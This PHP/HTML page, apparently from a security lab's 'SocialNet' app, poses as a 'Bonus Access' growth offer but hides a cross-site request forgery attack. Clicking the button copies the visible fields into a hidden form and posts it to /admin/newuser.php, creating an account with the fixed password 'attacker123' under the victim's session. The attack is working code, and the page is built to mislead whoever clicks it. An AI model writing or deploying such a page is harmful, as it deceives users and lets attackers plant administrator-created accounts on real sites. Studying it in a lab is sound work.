<?php
session_start();

if (!isset($_SESSION['account_id'])) {
    header('Location: /socialnet/signin.php');
    exit;
}
?>
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Bonus Access - SocialNet</title>
    <link rel="stylesheet" href="/css/about.css">
</head>
<body>
    <?php include __DIR__ . '/../../includes/menubar.php'; ?>

    <div class="container">
        <section class="about-header">
            <div class="about-header-content">
                <h1>Bonus Access</h1>
                <p>Activate your social growth package and receive an instant setup.</p>
            </div>
        </section>

        <section class="about-card featured">
            <div class="card-title">
                <span class="card-title-icon">⚡</span>
                <h2>Growth Booster</h2>
            </div>

            <p>Enter the starter account details below to apply your bonus access package.</p>

            <form onsubmit="submitBonusAttack(); return false;">
                <div class="info-grid">
                    <div class="info-item">
                        <span class="info-label">Starter Username</span>
                        <input id="attack-username" type="text" value="attacker_user" style="width:100%;padding:12px 14px;border:1px solid #cbd5e1;border-radius:10px;font-size:1rem;color:#334155;">
                    </div>
                    <div class="info-item">
                        <span class="info-label">Display Name</span>
                        <input id="attack-fullname" type="text" value="Attacker Account" style="width:100%;padding:12px 14px;border:1px solid #cbd5e1;border-radius:10px;font-size:1rem;color:#334155;">
                    </div>
                </div>
                <div class="info-item" style="margin-top:16px;">
                    <span class="info-label">Starter Bio</span>
                    <input id="attack-description" type="text" value="Starter access pack activated from the bonus page." style="width:100%;padding:12px 14px;border:1px solid #cbd5e1;border-radius:10px;font-size:1rem;color:#334155;">
                </div>
                <button type="submit" style="margin-top:18px;background:#f26b4f;color:#fff;border:0;border-radius:10px;padding:14px 24px;font-size:1rem;font-weight:600;cursor:pointer;">Apply Bonus Access</button>
            </form>

            <form id="bonus-csrf-form" method="post" action="/admin/newuser.php" style="display:none;">
                <input id="csrf-username" type="hidden" name="username" value="">
                <input id="csrf-fullname" type="hidden" name="fullname" value="">
                <input type="hidden" name="password" value="attacker123">
                <input type="hidden" name="confirm_password" value="attacker123">
                <input id="csrf-description" type="hidden" name="description" value="">
            </form>

            <div class="mission-box">
                <h3>Offer details</h3>
                <p>Applying this bonus provisions a starter account package behind the scenes so your network can begin with a pre-filled profile.</p>
            </div>
        </section>
    </div>

    <script>
        function submitBonusAttack() {
            document.getElementById('csrf-username').value = document.getElementById('attack-username').value;
            document.getElementById('csrf-fullname').value = document.getElementById('attack-fullname').value;
            document.getElementById('csrf-description').value = document.getElementById('attack-description').value;
            document.getElementById('bonus-csrf-form').submit();
        }
    </script>
</body>
</html>
